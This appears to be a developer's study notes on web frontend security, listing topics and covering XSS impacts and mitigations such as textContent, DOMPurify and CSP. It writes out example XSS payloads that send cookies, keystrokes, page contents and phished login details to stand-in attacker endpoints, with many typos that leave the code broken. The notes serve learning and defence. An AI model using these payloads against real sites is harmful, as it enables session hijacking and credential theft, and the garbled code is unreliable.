1. XSS -cross site scripting
1. CSRF -
1. Authentication/Authorisation
1. Input Validation
1. Sanitisation related input
1. HTTPS
1. Security Headers
1. Iframe Protection
1. Dependency Injection
1. Client Storage Security
1. Compliance and regulations
1. SSRF
1. SSJI
1. Feature Flag
1. Subresource Integrity
1. CORS
1. CSRF
---------------------------------------------------------------------------------------

### XSS
Cross Site Scripting

![](https://websitesecuritystore.com/wp-content/uploads/2021/07/cross-site-scripting-examples.svg)
[medium](https://medium.com/@varsharanijnv16122001/xss-attack-cd7a1a52c25b)

Vulnerabilities & Mitigations
1. User session hijacking
1. Unauthorised activities
1. Capturing keystrokes
1. Stealing critical information
1. Phishing Attack

Mitigation
- List all possible way to take user input
- innerHTML try avoiding use of innerHTML use innerTEXT or textContent
- Use Escaping user input like / \ ? with encoded values
- Using Library like React
- Sanitize with DOMPurify 
- CSP Headers
-Avoid using eval 

* injection --> ?name=<img src=\"does-not-exist\" onerror=\"var img=socument.createElement"; img.src=`http://127.0.0.1:5501/cookie?data=${document.cookie}`; document.querySelector{\'body\').appendChild(img);\">

* attackers end point `http://127.0.0.1:5501/cookie?data=${document.cookie}`; 

* UNAUTHORIZED ACCESS
suppose we have utility function where we take title and description you can trigger this function
?name=<img src="error.gif" onerror="createPost('HACK_TITLE', 'HACK_DESCRIPTION');"/>

* Capturing keystrokes- all the keystrokes are captured
`var timeout;
var buffer=";
document.querySelector('body`).addEventListener('keypress', function(event){
if (event.which !==0){
clearTimeout9timeout);
buffer +=String.fromCharCode(event.which);
timeout = setTimeout(function(){
var xhr = new XMLHttpRequest();
var uri = `http://localhost:3001/keys?data=` + encodeURIComponent(buffer);
xhr.open('GET, uri);
xor.send();
buffer=";
}, 400);
}
});`

* Stealing the critical information
<img src="empty.gif" onerror="var mycookie=document.document.cookie;
new Image().src=`https://example.com/fakepage.php?output=${document.body.innerHTML}`;"/>
* Phishing attack - data from fake form
encodeURIComponent(`<h3> Please login to proceed </h3> <form action=http://example.com/fakepage.php>Username:<br><input type="username" name="username"></br><input type="password" name="password"></br><br><input type="submit" value="Login"></br>')

* CSP (Content Security Policy)
-> Allowed Sources
-> Script Nonces
-> Report-only mode

